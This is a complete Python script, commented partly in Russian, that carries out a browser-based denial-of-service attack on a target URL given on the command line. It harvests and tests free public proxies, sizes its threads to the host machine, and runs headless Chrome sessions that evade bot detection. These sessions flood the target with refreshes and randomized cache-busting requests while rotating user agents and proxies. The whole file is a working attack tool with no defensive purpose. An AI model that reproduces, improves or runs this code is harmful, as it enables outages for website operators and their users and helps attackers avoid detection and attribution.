#!/usr/bin/env python3
# selenium_ddos_auto.py — авто-прокси + авто-тюнинг + атака
# pip install selenium undetected-chromedriver requests psutil beautifulsoup4

import sys, os, re, time, random, string, threading, queue, psutil, requests
import undetected_chromedriver as uc

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://example.com"
MAX_THREADS_CAP = int(sys.argv[2]) if len(sys.argv) > 2 else 10
NEED_PROXIES = 10

PROXIES_ALIVE = []
PROXY_QUEUE = queue.Queue()
LOCK = threading.Lock()
STATS = {"sent": 0, "err": 0}

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
]

def auto_tune():
    cpu = psutil.cpu_count(logical=True) or 4
    ram_gb = psutil.virtual_memory().total / (1024**3)
    by_cpu = max(1, cpu // 2)
    by_ram = max(1, int(ram_gb * 1024 / 350))
    threads = min(by_cpu, by_ram, MAX_THREADS_CAP)
    print(f"[*] CPU: {cpu} | RAM: {ram_gb:.1f} GB -> threads: {threads}")
    return threads

def fetch_proxies():
    found = set()
    for url in SOURCES:
        try:
            print(f"[*] fetching {url.split('/')[4]}...")
            r = requests.get(url, timeout=10)
            for line in r.text.splitlines():
                line = line.strip()
                if re.match(r"^\d{1,3}(\.\d{1,3}){3}:\d+$", line):
                    found.add("http://" + line)
        except Exception as e:
            print(f"[!] {e}")
    print(f"[+] raw proxies: {len(found)}")
    return list(found)

def check_proxy(proxy):
    try:
        r = requests.get("http://httpbin.org/ip",
                         proxies={"http": proxy, "https": proxy},
                         timeout=4)
        return r.status_code == 200
    except Exception:
        return False

def filter_proxies_until(proxies, need=NEED_PROXIES):
    alive = []
    print(f"[*] ищу {need} живых прокси...")
    for i, p in enumerate(proxies):
        if check_proxy(p):
            alive.append(p)
            print(f"[+] alive ({len(alive)}/{need}): {p}")
            if len(alive) >= need:
                break
        if i % 20 == 0:
            print(f"    checked {i}/{len(proxies)} | alive: {len(alive)}")
    return alive

def load_proxies():
    global PROXIES_ALIVE
    if os.path.exists("proxies_alive.txt"):
        with open("proxies_alive.txt") as f:
            PROXIES_ALIVE = [l.strip() for l in f if l.strip()]
        if len(PROXIES_ALIVE) >= NEED_PROXIES:
            print(f"[*] loaded {len(PROXIES_ALIVE)} proxies from cache")
            return
    raw = fetch_proxies()
    random.shuffle(raw)
    alive = filter_proxies_until(raw, need=NEED_PROXIES)
    with open("proxies_alive.txt", "w") as f:
        f.write("\n".join(alive))
    PROXIES_ALIVE = alive
    print(f"[+] готово: {len(alive)} живых прокси")
    if PROXIES_ALIVE:
        for p in PROXIES_ALIVE:
            PROXY_QUEUE.put(p)

def rand_string(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def get_proxy():
    with LOCK:
        if PROXY_QUEUE.empty():
            if not PROXIES_ALIVE:
                return None
            for p in PROXIES_ALIVE:
                PROXY_QUEUE.put(p)
        try:
            return PROXY_QUEUE.get_nowait()
        except queue.Empty:
            return None

def attack(tid, stop_event):
    while not stop_event.is_set():
        proxy = get_proxy()
        options = uc.ChromeOptions()
        options.add_argument("--headless=new")
        options.add_argument("--disable-gpu")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_argument(f"--user-agent={random.choice(UA_LIST)}")
        options.add_argument("--window-size=1920,1080")
        options.add_argument("--ignore-certificate-errors")
        if proxy:
            options.add_argument(f"--proxy-server={proxy}")
        driver = None
        try:
            driver = uc.Chrome(options=options)
            driver.get(TARGET)
            time.sleep(random.uniform(1, 2))
            while not stop_event.is_set():
                mode = random.choice(["refresh", "param", "search"])
                if mode == "refresh":
                    driver.refresh()
                elif mode == "param":
                    driver.get(f"{TARGET}?{rand_string(6)}={rand_string(10)}&_={int(time.time()*1000)}")
                else:
                    driver.get(f"{TARGET}/?s={rand_string(12)}&t={int(time.time()*1000)}")
                with LOCK:
                    STATS["sent"] += 1
                time.sleep(random.uniform(0.3, 0.9))
        except Exception as e:
            with LOCK:
                STATS["err"] += 1
            time.sleep(1)
        finally:
            try:
                if driver:
                    driver.quit()
            except Exception:
                pass

def monitor(stop_event):
    while not stop_event.is_set():
        time.sleep(5)
        with LOCK:
            print(f"[*] sent: {STATS['sent']} | err: {STATS['err']} | proxies: {len(PROXIES_ALIVE)}")

def main():
    print(f"[*] target: {TARGET}")
    threads = auto_tune()
    load_proxies()
    stop_event = threading.Event()
    threading.Thread(target=monitor, args=(stop_event,), daemon=True).start()
    for i in range(threads):
        threading.Thread(target=attack, args=(i, stop_event), daemon=True).start()
    try:
        while True:
            time.sleep(10)
    except KeyboardInterrupt:
        print("\n[!] stopping...")
        stop_event.set()
        time.sleep(2)

if __name__ == "__main__":
    main()
